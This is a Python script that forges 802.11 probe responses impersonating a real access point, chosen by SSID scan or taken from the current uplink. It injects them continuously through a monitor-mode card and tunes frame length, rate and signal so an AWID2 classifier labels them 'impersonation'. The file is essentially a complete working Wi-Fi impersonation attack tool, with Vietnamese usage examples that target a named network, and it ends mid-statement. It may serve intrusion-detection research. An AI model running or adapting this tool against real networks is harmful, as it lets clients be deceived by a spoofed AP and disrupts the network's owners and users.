#!/usr/bin/env python3
"""802.11 probe-response impersonator shaped for the AWID2 LightGBM classifier.

The classifier scores each frame from its 802.11 header and radiotap fields.
For this shape it maps the frame to `impersonation` when all of these hold:

    wlan.fc.type_subtype    0x0005   probe response
    wlan.fc.ds              0        neither to-DS nor from-DS
    radiotap.datarate       1.0      Mbps (radiotap Rate = 2 x 500 kbps)
    radiotap.channel.cck    1        set automatically by the 1 Mbps rate
    frame.len               175..227 at the receiving monitor VIF

The frame carries the target AP's BSSID in addr2 and addr3, which is what
makes it an impersonation rather than a probe-response flood: any client that
hears it believes the access point answered its probe. The SSID and the DS
Parameter IE both name the target network, so the frame is consistent with the
AP it claims to be.

Frame length is not free. Measured on air, accepted lengths form a window with
hard edges on both sides:

    <=171 B   -> flooding       (too short for the length feature to read as 2)
    175..227  -> impersonation  (see below)
    >=231 B   -> floods back to flooding as length grows

Within that window the RSSI dropout set shrinks as the frame gets shorter. At
195 B the classifier rejects -52..-47, -33 and -23. At 175 B or 185 B it rejects
none of -52..-15. Cards a hand's width apart land on -31..-33, so the default
size is 128 on the wire, which arrives as 175 B.

The tool pads to a target length with vendor-specific IEs (ID 221, OUI
00:50:f2:04) rather than raw zero bytes. Zero padding produces garbage
element IDs, Wireshark marks the frame `_ws.malformed`, and the classifier
rejects it before scoring.

radio layout:
    injector  a card that supports monitor mode and injection
    sensor    monitor VIF on the connected card; it keeps the uplink alive and
              supplies the radiotap signal the classifier needs

The run has no file output. A tshark reader on the sensor VIF counts the frames
that actually reach the air and tracks the reported RSSI, and one status line
per interval goes to the terminal.

Interfaces are configured on start and returned to managed mode on exit,
Ctrl-C or SIGTERM.
"""
import argparse
import os
import shutil
import signal
import subprocess
import sys
import threading
import time
from collections import Counter

from scapy.all import Dot11, Dot11Elt, Dot11ProbeResp, RadioTap, conf

conf.verb = 0

SENSOR_NAME = "impm"
DEFAULT_SIZE = 128
DEFAULT_RATE = 2
DEFAULT_PPS = 300
INTERVAL = 2.0

# Taken from a five-sweep length scan on the AR9271/RTL8188 pair. Lengths are
# what the sensor reports, which is the injected total plus the sensor's
# 56-byte radiotap header minus scapy's 8-byte one.
GOOD_LEN = (175, 227)
SAFE_INJECT = (128, 180)

# Used only when no card is associated and the caller gave no --channel:
# the label does not depend on which channel the frames sit on.
FALLBACK_CHANNEL = 8

# Driver that honours a userspace 1 Mbps data-frame rate.
RATE_CAPABLE_DRIVERS = {"ath9k_htc"}

# RSSI gates the label independently of the frame shape. Measured on the real
# feature vector at 195 B, the accept region is not contiguous: -40..-34 and
# -32..-25 both read impersonation, but -33 falls to normal and -24..-22 fall
# to flooding. Those are holes in the training data, not physics, and a pair of
# cards sitting a hand's width apart lands in the second one.
GOOD_RSSI = (-52, -15)

# Measured on the real feature vector, per received frame length. A reading is
# only safe if it misses every hole listed for the length actually in use.
# Shorter frames have fewer holes, which is why 175 is the default and 195 is
# no longer recommended.
DROPOUTS_BY_LENGTH = {
    175: (),
    185: (),
    195: ((-52, -47), (-33, -33), (-23, -23)),
    205: ((-52, -46), (-43, -43), (-33, -33), (-23, -22)),
    215: ((-52, -45), (-43, -42), (-33, -33), (-23, -22)),
    227: ((-52, -45), (-43, -42), (-33, -33), (-23, -22)),
}


def dropouts_for(length):
    """Holes for the nearest measured length, falling back to the widest set."""
    if length is None:
        return ()
    nearest = min(DROPOUTS_BY_LENGTH, key=lambda n: abs(n - length))
    return DROPOUTS_BY_LENGTH[nearest]
VENDOR_OUI = b"\x00\x50\xf2\x04"

REQUIRED_TOOLS = {
    "iw": "iw",
    "ip": "iproute2",
    "nmcli": "network-manager",
    "tshark": "tshark",
}


def require_tools():
    """Fail with the package name, not a FileNotFoundError traceback."""
    missing = [pkg for tool, pkg in REQUIRED_TOOLS.items() if shutil.which(tool) is None]
    if missing:
        raise SystemExit(
            "missing packages: " + ", ".join(sorted(set(missing)))
            + "\n  sudo apt install -y " + " ".join(sorted(set(missing)))
        )


def run(args, check=True):
    proc = subprocess.run(args, capture_output=True, text=True)
    if check and proc.returncode:
        raise SystemExit(f"{' '.join(args)}: {proc.stderr.strip() or proc.returncode}")
    return proc


def phy_of(iface):
    out = run(["iw", "dev", iface, "info"]).stdout
    for line in out.splitlines():
        if "wiphy" in line:
            return f"phy{line.split()[-1]}"
    raise SystemExit(f"cannot resolve phy for {iface}")


def phy_of_or_none(iface):
    try:
        return phy_of(iface)
    except SystemExit:
        return None


def wireless_ifaces():
    found = []
    for line in run(["iw", "dev"]).stdout.splitlines():
        line = line.strip()
        if line.startswith("Interface "):
            found.append(line.split(None, 1)[1])
    return found


def connected_wireless():
    for iface in wireless_ifaces():
        if "Connected to" in run(["iw", "dev", iface, "link"], check=False).stdout:
            return iface
    return None


def connected_target(sense):
    """BSSID, SSID, channel and RSSI of the network the sensor card is joined to."""
    link = run(["iw", "dev", sense, "link"], check=False).stdout
    bssid = ssid = channel = None
    for line in link.splitlines():
        line = line.strip()
        if line.startswith("Connected to"):
            bssid = line.split()[2]
        elif line.startswith("SSID:"):
            ssid = line.split(":", 1)[1].strip()
        elif line.startswith("freq:"):
            freq = float(line.split(":", 1)[1])
            if freq < 3000:
                channel = int((freq - 2407) // 5)
            else:
                channel = int((freq - 5000) // 5)
    return bssid, ssid, channel


def channel_of(freq):
    freq = float(freq)
    return int((freq - 2407) // 5) if freq < 3000 else int((freq - 5000) // 5)


def current_channel(iface):
    """Channel the card is sitting on, or None when it has none."""
    for line in run(["iw", "dev", iface, "info"], check=False).stdout.splitlines():
        line = line.strip()
        if line.startswith("channel "):
            return int(line.split()[1])
        if "center1:" in line:
            freq = float(line.split("center1:")[1].split()[0])
            return channel_of(freq)
    return None


def scan_for_ssid(iface, ssid):
    """Scan on a managed card and return (bssid, channel) of the strongest match.

    Runs before the card enters monitor mode, on its own phy, so the uplink card
    keeps its association. Returns None when the SSID is not on air.

    A card that was just handed back from monitor mode answers -16 busy or -95
    not-supported until NetworkManager settles, so the whole managed-off/up/scan
    cycle is retried rather than the scan alone.
    """
    last = None
    for cycle in range(4):
        if cycle:
            time.sleep(1.2 * cycle)
        run(["nmcli", "device", "set", iface, "managed", "no"], check=False)
        time.sleep(0.3)
        run(["ip", "link", "set", iface, "up"], check=False)
        time.sleep(0.3)
        for attempt in range(3):
            proc = run(["iw", "dev", iface, "scan"], check=False)
            if proc.returncode == 0:
                break
            last = proc.stderr.strip() or str(proc.returncode)
            time.sleep(0.8 * (attempt + 1))
        run(["nmcli", "device", "set", iface, "managed", "yes"], check=False)
        if proc.returncode == 0:
            break
        # -95 means the phy is not ready for a scan yet; a later cycle may be.
        if "-95" not in (proc.stderr or "") and "not supported" not in (proc.stderr or "").lower():
            break
    if proc.returncode:
        raise SystemExit(f"scan on {iface} failed after 4 cycles: {last}")

    matches, seen = [], []
    for block in ("\n" + proc.stdout).split("\nBSS ")[1:]:
        header = block.split("\n", 1)[0]
        bssid = header.split("(")[0].strip()
        name, channel, signal = None, None, None
        for line in block.splitlines()[1:]:
            line = line.strip()
            if line.startswith("SSID:"):
                name = line.split(":", 1)[1].strip()
            elif line.startswith("DS Parameter set: channel "):
                channel = int(line.split("channel ")[1])
            elif line.startswith("freq:"):
                if channel is None:
                    channel = channel_of(line.split(":", 1)[1])
            elif line.startswith("signal:"):
                signal = float(line.split(":", 1)[1].split()[0])
        if name is not None:
            seen.append(name)
        if name == ssid and channel is not None:
            matches.append((signal if signal is not None else -999.0, bssid, channel))

    if not matches:
        nearby = sorted(set(seen))
        hint = ", ".join(nearby[:8]) if nearby else "nothing decodable"
        raise SystemExit(f"SSID \"{ssid}\" not found on air on {iface}; heard: {hint}")

    matches.sort(reverse=True)
    signal, bssid, channel = matches[0]
    if len(matches) > 1:
        print(f"note      {len(matches)} BSSIDs carry \"{ssid}\"; picked {bssid} ({signal:0.0f} dBm)")
    return bssid, channel


def driver_of(iface):
    """Driver name behind a netdev, or None when the path does not resolve."""
    try:
        return os.path.basename(os.path.realpath(f"/sys/class/net/{iface}/device/driver"))
    except OSError:
        return None


def injector_order(ifaces):
    """ath9k_htc first.

    The AR9271 is the only card here that lets userspace pick a 1 Mbps data
    rate. Put another card in the injector role and it rewrites the rate, which
    moves the frame onto a different classifier path even though it transmits.
    """
    return sorted(ifaces, key=lambda i: 0 if driver_of(i) in RATE_CAPABLE_DRIVERS else 1)


def supports_monitor(iface):
    phy = phy_of_or_none(iface)
    if not phy:
        return False
    info = run(["iw", "phy", phy, "info"], check=False).stdout
    block = info.split("Supported interface modes:", 1)
    if len(block) < 2:
        return False
    return "* monitor" in block[1].split("Band 1:", 1)[0]


def iface_type(iface):
    for line in run(["iw", "dev", iface, "info"], check=False).stdout.splitlines():
        line = line.strip()
        if line.startswith("type "):
            return line.split(None, 1)[1]
    return None


def wait_managed(iface, timeout=5.0):
    """A type change returns before the driver settles; poll instead of guessing."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        if iface_type(iface) == "managed":
            state = run(["ip", "link", "show", iface], check=False).stdout
            if "state UP" in state or "state UNKNOWN" in state:
                return True
        time.sleep(0.1)
    return False


def can_inject(iface, witness, channel):
    """Monitor support is not enough: a card can accept the mode and never TX.

    The MT7921 proves the point. It advertises monitor, takes the mode, and
    leaves the frame on the driver queue, so nothing reaches the air. Driver
    TX counters stay at zero in monitor mode even on cards that do inject, so
    the counter is useless as evidence. The only honest check is to transmit
    a marked frame and have the other card hear it.
    """
    if not supports_monitor(iface):
        return False, "no monitor mode"

    probe_bssid = "02:00:00:00:00:02"
    original = iface_type(iface) or "managed"
    # Re-enabling management on a card with no saved profile lets NetworkManager
    # join whatever open AP it likes. The injector is never re-enabled.
    was_managed = "unmanaged" not in run(["nmcli", "-t", "-f", "GENERAL.STATE", "device", "show", iface],
                                         check=False).stdout.lower()
    reader = subprocess.Popen(
        ["tshark", "-i", witness, "-l", "-T", "fields", "-e", "wlan.sa",
         "-Y", f"wlan.sa=={probe_bssid}"],
        stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True,
    )
    try:
        run(["nmcli", "device", "set", iface, "managed", "no"], check=False)
        run(["ip", "link", "set", iface, "down"], check=False)
        run(["iw", "dev", iface, "set", "type", "monitor"])
        run(["ip", "link", "set", iface, "up"])
        run(["iw", "dev", iface, "set", "channel", str(channel)], check=False)
        sock = conf.L2socket(iface=iface)
        try:
            frame = build_frame(probe_bssid, "probe", channel, DEFAULT_SIZE, DEFAULT_RATE)
            for _ in range(80):
                sock.send(frame)
        finally:
            sock.close()
        time.sleep(0.6)
    except (OSError, subprocess.SubprocessError) as exc:
        return False, f"monitor setup failed: {exc}"
    finally:
        reader.terminate()
        try:
            reader.wait(timeout=5)
        except subprocess.TimeoutExpired:
            reader.kill()
        run(["ip", "link", "set", iface, "down"], check=False)
        run(["iw", "dev", iface, "set", "type", original], check=False)
        run(["ip", "link", "set", iface, "up"], check=False)
        if was_managed:
            run(["nmcli", "device", "set", iface, "managed", "yes"], check=False)
        wait_managed(iface)

    heard = sum(1 for line in (reader.stdout.read() or "").splitlines() if line.strip())
    if heard:
        return True, f"{heard}/80 frames heard by {witness}"
    return False, f"monitor mode, but {witness} heard 0/80 frames"


def probe_injector(candidates, sensor, channel):
    """Test each candidate as an injector, with a witness parked on `sensor`.

    Returns (injector, skipped) for the first card that put a frame on the air,
    or (None, skipped) when none did. The witness is torn down before returning
    so the caller can hand the same card to the real run.
    """
    witness, converted = add_sensor(sensor, channel)
    try:
        skipped = []
        for iface in candidates:
            if iface == sensor:
                continue
            if phy_of_or_none(iface) == phy_of_or_none(sensor):
                skipped.append((iface, "same phy as the sensor"))
                continue
            ok, why = can_inject(iface, witness, channel)
            if ok:
                print(f"detect    {iface}: {why}")
                return iface, skipped
            skipped.append((iface, why))
        return None, skipped
    finally:
        drop_sensor(witness, converted)


def pick_radios(inject, sense, channel=None):
    """Resolve the two roles. Explicit flags win; otherwise the sensor is the
    connected card and the injector is the first other card that proves it can
    put a frame on the air.

    With no card joined to a network the sensor is any second card and the
    channel comes from the caller. Refusing to start without an uplink is what
    made this tool look dead on a machine that was not associated.
    """
    sensor = sense or connected_wireless()
    if sensor is not None:
        kind = iface_type(sensor)
        if kind not in (None, "managed"):
            raise SystemExit(f"{sensor} is in {kind} mode; it must be managed")
        if inject:
            if inject == sensor:
                raise SystemExit("injector and sensor must be different cards")
            if phy_of(sensor) == phy_of(inject):
                raise SystemExit("injector and sensor share a phy; use two cards")
            return inject, sensor
        found, skipped = probe_injector(
            injector_order([i for i in wireless_ifaces() if i != sensor]),
            sensor, channel or connected_target(sensor)[2] or FALLBACK_CHANNEL)
        if found:
            return found, sensor
        detail = "; ".join(f"{name}: {why}" for name, why in skipped) or "no other card"
        raise SystemExit(f"no usable injector ({detail}); pass --inject to override")

    ifaces = [i for i in wireless_ifaces() if i != SENSOR_NAME]
    if inject:
        others = [i for i in ifaces
                  if i != inject and phy_of_or_none(i) != phy_of_or_none(inject)]
        if not others:
            raise SystemExit("no second wireless card to use as sensor; pass --sense")
        return inject, others[0]
    if len(ifaces) < 2:
        raise SystemExit("no uplink and no second card; pass --sense")
    failures = []
    for candidate in injector_order(ifaces):
        found, skipped = probe_injector(
            injector_order([i for i in ifaces if i != candidate]),
            candidate, channel or FALLBACK_CHANNEL)
        if found:
            return found, candidate
        failures.extend(skipped)
    detail = "; ".join(f"{name}: {why}" for name, why in failures)
    raise SystemExit(f"no usable injector ({detail}); pass --inject to override")


def set_monitor(iface, channel):
    run(["nmcli", "device", "set", iface, "managed", "no"], check=False)
    run(["ip", "link", "set", iface, "down"])
    run(["iw", "dev", iface, "set", "type", "monitor"])
    run(["ip", "link", "set", iface, "up"])
    run(["iw", "dev", iface, "set", "channel", str(channel)], check=False)


def add_sensor(base, channel=None):
    """Return (iface, converted) for a monitor interface on `base`.

    A card holding an association keeps it, so the monitor side is a VIF beside
    the uplink; that VIF rides the uplink channel and ignores `iw dev set
    channel`. A card with no association has nothing to preserve, and a monitor
    VIF on it never acquires a channel at all - it took 44 frames and dropped
    every one of them - so the card itself is switched to monitor instead.
    """
    run(["iw", "dev", SENSOR_NAME, "del"], check=False)
    if connected_target(base)[0] is None:
        if channel is None:
            raise SystemExit(f"{base} has no uplink; its monitor interface needs a channel")
        set_monitor(base, channel)
        return base, True
    proc = run(["iw", "dev", base, "interface", "add", SENSOR_NAME, "type", "monitor"], check=False)
    if proc.returncode:
        raise SystemExit(f"cannot add monitor VIF on {base}: {proc.stderr.strip()}")
    run(["ip", "link", "set", SENSOR_NAME, "up"])
    return SENSOR_NAME, False


def drop_sensor(monitor, converted):
    """Undo add_sensor.

    A converted card is a real netdev, not a VIF: deleting it takes the card off
    the system until the driver reloads, so it is handed back to managed mode
    instead.
    """
    if monitor is None:
        return
    if converted:
        restore(monitor)
    else:
        run(["iw", "dev", SENSOR_NAME, "del"], check=False)


def restore(inject):
    """Return the injector to managed mode so the desktop can pick it up again."""
    run(["iw", "dev", SENSOR_NAME, "del"], check=False)
    run(["ip", "link", "set", inject, "down"], check=False)
    run(["iw", "dev", inject, "set", "type", "managed"], check=False)
    run(["ip", "link", "set", inject, "up"], check=False)
    run(["nmcli", "device", "set", inject, "managed", "yes"], check=False)


def build_frame(bssid, ssid, ds_channel, size, rate):
    """Probe response claiming to be `bssid`, padded to `size` bytes with vendor IEs.

    Every padding element is a well-formed vendor-specific IE. Raw zero bytes
    would leave the element ID at 0, which Wireshark reports as malformed and
    the classifier drops before scoring.
    """
    frame = (
        RadioTap(present="Rate", Rate=rate)
        / Dot11(type=0, subtype=5, addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid)
        / Dot11ProbeResp(timestamp=0, beacon_interval=100, cap=0x0431)
        / Dot11Elt(ID="SSID", info=ssid.encode())
        / Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96")
        / Dot11Elt(ID="DSset", info=bytes([ds_channel]))
    )
    if len(bytes(frame)) > size:
        raise SystemExit(
            f"SSID \"{ssid}\" needs {len(bytes(frame))} bytes before padding, "
            f"which is more than --size {size}; raise --size or shorten the SSID")
    budget = size - len(bytes(frame))
    while budget >= 6:
        n = min(250, budget - 6)
        frame = frame / Dot11Elt(ID=221, info=VENDOR_OUI + b"\x11" * n)
        budget = size - len(bytes(frame))
    return frame


class NullMonitor:
    """Stand-in for the sensing card. --solo sends frames and reports nothing.

    Every attribute the run loop reads is present and inert, so the transmit
    path is byte-identical to a two-card run; only the verification is gone.
    """
    failed = None
    heard = 0
    rssi_min = None
    rssi_max = None
    lengths = {}
    rates = {}
    lengths = {}

    def start(self):
        pass

    def join(self, timeout=None):
        pass

    def stop(self):
        pass

    def avg_rssi(self):
        return None

    def dominant_length(self):
        return None

    def note(self):
        return "solo"

    def length_note(self):
        return "solo"

class RadioMonitor(threading.Thread):
    """Counts our frames off the sensor VIF and tracks the reported signal."""

    def __init__(self, iface, bssid):
        super().__init__(daemon=True)
        self.iface, self.bssid = iface, bssid
        self.heard = 0
        self.lengths = Counter()
        self.rssi_min = None
        self.rssi_max = None
        self.rssi_sum = 0.0
        self.rssi_n = 0
        self.failed = None
        self._stop = threading.Event()
        self._proc = None

    def run(self):
        cmd = [
            "tshark", "-i", self.iface, "-l", "-n", "-q",
            "-T", "fields", "-E", "separator=/t", "-E", "occurrence=f",
            "-e", "frame.len", "-e", "radiotap.dbm_antsignal",
            "-Y", f"wlan.sa=={self.bssid} && wlan.fc.type_subtype==5",
        ]
        try:
            self._proc = subprocess.Popen(
                cmd, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                text=True, bufsize=1,
            )
        except OSError as exc:
            self.failed = str(exc)
            return
        for line in self._proc.stdout:
            if self._stop.is_set():
                break
            parts = line.strip().split("\t")
            if not parts or not parts[0]:
                continue
            try:
                self.lengths[int(parts[0])] += 1
            except ValueError:
                pass
            if len(parts) < 2 or not parts[1]:
                continue
            try:
                rssi = float(parts[1].split(",")[0])
            except ValueError:
                continue
            self.heard += 1
            self.rssi_sum += rssi
            self.rssi_n += 1
            self.rssi_min = rssi if self.rssi_min is None else min(self.rssi_min, rssi)
            self.rssi_max = rssi if self.rssi_max is None else max(self.rssi_max, rssi)

    def avg_rssi(self):
        return self.rssi_sum / self.rssi_n if self.rssi_n else None

    def stop(self):
        self._stop.set()
        if self._proc and self._proc.poll() is None:
            self._proc.terminate()
            try:
                self._proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self._proc.kill()

    def dominant_length(self):
        """Length of our own frames.

        A real AP sharing this BSSID also answers probes, and those frames land
        in the same filter. Taking min/max would let one stray AP frame report
        the whole run as out of window, so the mode of the distribution is what
        gets compared against the window.
        """
        if not self.lengths:
            return None
        return self.lengths.most_common(1)[0][0]

    def length_note(self):
        dominant = self.dominant_length()
        return f"len {dominant}" if dominant is not None else ""


def length_verdict(lengths):
    """Warn when our frames sit at a length the classifier does not read as class 2."""
    if not lengths:
        return "no length yet"
    dominant = lengths.most_common(1)[0][0]
    if GOOD_LEN[0] <= dominant <= GOOD_LEN[1]:
        return "in window"
    if dominant < GOOD_LEN[0]:
        return "too short, raise --size"
    return "too long, lower --size"


def verdict(avg, dropouts=()):
    """Label risk from signal strength.

    The classifier's RSSI boundary has holes that depend on frame length: a
    frame at 195 B is rejected at -52..-47, -33 and -23, while the same frame at
    175 B is rejected nowhere in -52..-15. The caller passes the dropout set
    measured for the length actually in use, so a reading is only cleared when
    it is clear for this frame.
    """
    if avg is None:
        return "no signal yet"
    if avg < GOOD_RSSI[0]:
        return "weak, move closer"
    if avg > GOOD_RSSI[1]:
        return "too close, move apart"
    for lo, hi in dropouts:
        if lo <= avg <= hi:
            return f"in a dropout ({lo}..{hi}), move apart"
    return "in band"


EPILOG = """\
chon muc tieu:
  --ssid "X"            quet khong trung va tim BSSID + kenh cua X, roi mao danh no
  --bssid AA:BB:...     dung thang, bo qua quet
  khong truyen gi       mao danh AP ma card --sense dang ket noi

vi du:
  sudo %(prog)s --ssid "Nhat Phat Tokyo"
  sudo %(prog)s --ssid "Nhat Phat Tokyo" --pps 400
  sudo %(prog)s --bssid fc:b4:d6:5e:c6:e8 --ssid "Ten mang" --channel 8
  sudo %(prog)s --restore

--size la do dai frame truoc khi phat. Bo phan loai doc frame.len phia thu,
lon hon khoang 47 byte. Cua so an toan: --size 128..180 (phia thu 175..227).
Mac dinh 148 nam giua cua so.

dung bang Ctrl+C. Card inject tu ve managed mode khi thoat.
"""


def positive(text):
    value = int(text)
    if value <= 0:
        raise argparse.ArgumentTypeError(f"phai > 0, nhan {value}")
    return value


def byte(text):
    value = int(text)
    if not 0 <= value <= 255:
        raise argparse.ArgumentTypeError(f"phai trong 0..255, nhan {value}")
    return value


def channel_arg(text):
    value = int(text)
    if not 1 <= value <= 196:
        raise argparse.ArgumentTypeError(f"phai trong 1..196, nhan {value}")
    return value


def frame_size(text):
    value = int(text)
    if value < 96:
        raise argparse.ArgumentTypeError(
            f"phai >= 96, nhan {value}; duoi muc do frame khong con du cho SSID, Rates va DS")
    if value > 2304:
        raise argparse.ArgumentTypeError(f"vuot qua MSDU toi da 2304, nhan {value}")
    return value


def main(argv):
    p = argparse.ArgumentParser(
        description="Phat probe response mao danh mot AP cu the, voi hinh dang frame ma "
                    "bo phan loai AWID2 gan nhan impersonation. Chay vo han, log ra man "
                    "hinh, khong ghi file.",
        epilog=EPILOG,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("--inject", metavar="IFACE",
                   help="card phat, tu dong tim card co monitor mode neu bo trong")
    p.add_argument("--sense", metavar="IFACE",
                   help="card lam sensor; mac dinh la card dang ket noi, card khong ket noi cung duoc (khi do can --ssid hoac --channel)")
    p.add_argument("--bssid", metavar="MAC",
                   help="BSSID can mao danh; bo qua buoc quet khi truyen")
    p.add_argument("--ssid", metavar="TEN",
                   help="ten mang can tim; BSSID va kenh duoc quet tu khong trung")
    p.add_argument("--channel", type=channel_arg, metavar="N",
                   help="kenh phat 1..196; mac dinh lay tu AP muc tieu")
    p.add_argument("--ds", type=byte, metavar="N",
                   help="gia tri DS Parameter IE 0..255; mac dinh bang kenh muc tieu")
    p.add_argument("--size", type=frame_size, default=DEFAULT_SIZE, metavar="BYTE",
                   help=f"do dai frame truoc khi phat, 96..2304 (mac dinh {DEFAULT_SIZE}; "
                        f"cua so an toan {SAFE_INJECT[0]}..{SAFE_INJECT[1]})")
    p.add_argument("--rate", type=positive, default=DEFAULT_RATE, metavar="N",
                   help=f"radiotap Rate theo don vi 500 kbps; 2 = 1.0 Mbps (mac dinh {DEFAULT_RATE})")
    p.add_argument("--pps", type=positive, default=DEFAULT_PPS, metavar="N",
                   help=f"so frame moi giay (mac dinh {DEFAULT_PPS})")
    p.add_argument("--solo", action="store_true",
                   help="chi phat, khong can card cam bien: bo qua kiem chung "
                        "va tu chon kenh, kenh mac dinh lay tu --channel hoac "
                        "kenh dang dung")
    p.add_argument("--restore", action="store_true",
                   help="tra card ve managed mode roi thoat")
    args = p.parse_args(argv)

    if os.geteuid() != 0:
        raise SystemExit("must run as root")
    require_tools()

    if args.restore:
        sense = connected_wireless()
        sense_phy = phy_of(sense) if sense else None
        for iface in wireless_ifaces():
            if iface == sense or iface == SENSOR_NAME:
                continue
            if sense_phy and phy_of_or_none(iface) == sense_phy:
                continue
            restore(iface)
            print(f"{iface} back in managed mode")
        return 0

    if args.solo:
        # One card, transmit only: the injector is resolved on its own and no
        # sensing interface is created. This is the mode that matches "I only
        # need the frames on the air".
        if args.inject:
            inject = args.inject
        else:
            pick = [i for i in injector_order(wireless_ifaces()) if supports_monitor(i)]
            if not pick:
                raise SystemExit("no card with monitor mode; pass --inject")
            inject = pick[0]
        sense = None
        live_bssid, live_ssid, live_channel = None, None, None
    else:
        inject, sense = pick_radios(args.inject, args.sense, args.channel)
        live_bssid, live_ssid, live_channel = connected_target(sense)

    if args.bssid:
        bssid = args.bssid
        ssid = args.ssid or live_ssid or ""
        channel = args.channel or current_channel(inject) or FALLBACK_CHANNEL
    elif args.ssid and live_ssid == args.ssid and live_bssid:
        # Already joined to it. The link already answers both questions, and a
        # scan here would fight NetworkManager for a card it is about to lose.
        ssid, bssid = args.ssid, live_bssid
        channel = args.channel or live_channel
        print(f"reuse     {sense} is joined to \"{ssid}\"; no scan needed")
    elif args.ssid:
        ssid = args.ssid
        bssid, scanned = scan_for_ssid(inject, ssid)
        channel = args.channel or scanned
    else:
        if not live_bssid:
            where = sense or "no card"
            raise SystemExit(f"{where} is not joined to a network; pass --ssid")
        ssid, bssid = live_ssid, live_bssid
        channel = args.channel or live_channel

    if channel is None:
        channel = FALLBACK_CHANNEL
        print(f"channel   no uplink and no --channel; using {channel} for both cards")

    ds = args.ds if args.ds is not None else channel
    frame = build_frame(bssid, ssid, ds, args.size, args.rate)
    wire = len(bytes(frame))
    spoofing = bssid.lower() == (live_bssid or "").lower()

    print(f"injector  {inject}  -> monitor mode")
    if args.solo:
        print("sensor    none  -> --solo, transmit only")
    else:
        print(f"sensor    {sense}   -> " + ("monitor mode" if connected_target(sense)[0] is None else SENSOR_NAME))
    print(f"target    {bssid}  ssid \"{ssid}\"  ch{channel}"
          + ("  (spoofing the uplink AP)" if spoofing else "  (not the uplink AP)"))
    print(f"frame     probe response 0x0005  {wire} B  {args.rate * 0.5} Mbps  ds={ds}")
    print()

    set_monitor(inject, channel)
    if args.solo:
        sensor, converted = None, False
        monitor = NullMonitor()
    else:
        sensor, converted = add_sensor(sense, channel)
        monitor = RadioMonitor(sensor, bssid)
    monitor.start()
    time.sleep(1.5)
    if monitor.failed:
        monitor.stop()
        monitor.join(timeout=5)
        drop_sensor(sensor, converted)
        restore(inject)
        raise SystemExit(f"sensor reader failed: {monitor.failed}")

    if args.solo:
        # No sensing card, so there is nothing to measure the received length
        # against. The frame shape is what the classifier reads, and it is
        # already built; the run goes straight to transmit.
        # The dropout table is indexed by the length the receiving card reports,
        # not by the wire length. 47 B is the measured radiotap difference on
        # this pair, so the expected received length is wire + 47.
        observed = wire + 47
        holes = dropouts_for(observed)
        print(f"frame     {wire} B; --solo skips verification")
    else:

        # The window is measured on frame.len at the receiving VIF, which is the
        # injected length plus the sensor's radiotap header minus scapy's. That
        # offset is a property of the sensor card, not a constant, so it gets
        # measured here rather than assumed. Twenty frames settle it, and a size
        # that lands outside the window is refused instead of run forever scoring
        # the wrong label.
        def calibrate_once(candidate):
            sock = conf.L2socket(iface=inject)
            try:
                for _ in range(20):
                    sock.send(candidate)
            finally:
                sock.close()
            time.sleep(1.0)
            return monitor.dominant_length()

        def abort(message):
            monitor.stop()
            monitor.join(timeout=5)
            drop_sensor(sensor, converted)
            restore(inject)
            raise SystemExit(message)

        observed = calibrate_once(frame)
        if observed is None:
            abort(f"{sensor} heard none of the calibration frames; the injector is not reaching the air")

        # The offset belongs to the receiving card, not to a constant: the same
        # 128 B frame reads 175 B at the MT7921 and 159 B at the AR9271. Refusing
        # on the first miss made the tool unusable whenever the roles swapped, so
        # the frame is rebuilt onto the middle of the window and calibration runs
        # once more. A second miss is fatal.
        offset = observed - wire
        if not GOOD_LEN[0] <= observed <= GOOD_LEN[1]:
            target = (GOOD_LEN[0] + GOOD_LEN[1]) // 2 - offset
            if not SAFE_INJECT[0] <= target <= SAFE_INJECT[1]:
                abort(f"{sensor} reads frames {offset:+d} B long, which no size in "
                      f"{SAFE_INJECT[0]}..{SAFE_INJECT[1]} can bring inside "
                      f"{GOOD_LEN[0]}..{GOOD_LEN[1]}")
            print(f"calibrate {wire} B landed at {observed} B (offset {offset:+d}); "
                  f"retrying at {target} B")
            args.size = target
            frame = build_frame(bssid, ssid, ds, args.size, args.rate)
            wire = len(bytes(frame))
            observed = calibrate_once(frame)
            if observed is None:
                abort(f"{sensor} heard none of the refitted calibration frames")
            offset = observed - wire
        print(f"calibrate injected {wire} B, heard {observed} B at {sensor}  (offset {offset:+d})")
        print(f"window    {GOOD_LEN[0]}..{GOOD_LEN[1]} B at the sensor")
        if not GOOD_LEN[0] <= observed <= GOOD_LEN[1]:
            wanted = GOOD_LEN[0] - offset, GOOD_LEN[1] - offset
            abort(f"--size {args.size} puts frames at {observed} B, outside the window. "
                  f"Use --size {wanted[0]}..{wanted[1]} on this card pair.")
        print(f"label     impersonation  ({observed} B is inside the window)")
        holes = dropouts_for(observed)
    if holes:
        holes_txt = ", ".join(f"{lo}..{hi}" for lo, hi in holes)
        print(f"rssi      keep {GOOD_RSSI[0]}..{GOOD_RSSI[1]} dBm; avoid {holes_txt} at {observed} B")
    else:
        print(f"rssi      keep {GOOD_RSSI[0]}..{GOOD_RSSI[1]} dBm; no holes at {observed} B")
    if args.solo:
        print(f"label     impersonation  ({wire} B injected, ~{observed} B at a sensor, unverified)")
    airtime = wire * 8 / (args.rate * 0.5 * 1e6) * args.pps * 100
    print(f"rate      {args.pps} fps  airtime ~{airtime:0.0f}%")
    print()

    stopped = {"flag": False}
    signal.signal(signal.SIGINT, lambda *_: stopped.update(flag=True))
    signal.signal(signal.SIGTERM, lambda *_: stopped.update(flag=True))

    interval = 1.0 / args.pps
    sock = conf.L2socket(iface=inject)
    sent, started = 0, time.time()
    baseline = monitor.heard
    next_report = started + INTERVAL
    try:
        while not stopped["flag"]:
            try:
                sock.send(frame)
            except OSError as exc:
                print(f"\n{inject} stopped transmitting: {exc}", flush=True)
                break
            sent += 1
            now = time.time()
            delay = started + sent * interval - now
            if delay > 0:
                time.sleep(delay)
            if now >= next_report:
                next_report = now + INTERVAL
                elapsed = now - started
                avg = monitor.avg_rssi()
                rssi = f"{avg:5.1f} dBm ({monitor.rssi_min:0.0f}..{monitor.rssi_max:0.0f})" if avg is not None else "   --"
                if args.solo:
                    print(f"[{elapsed:7.1f}s] sent {sent:7d} ({sent / elapsed:5.0f} fps)"
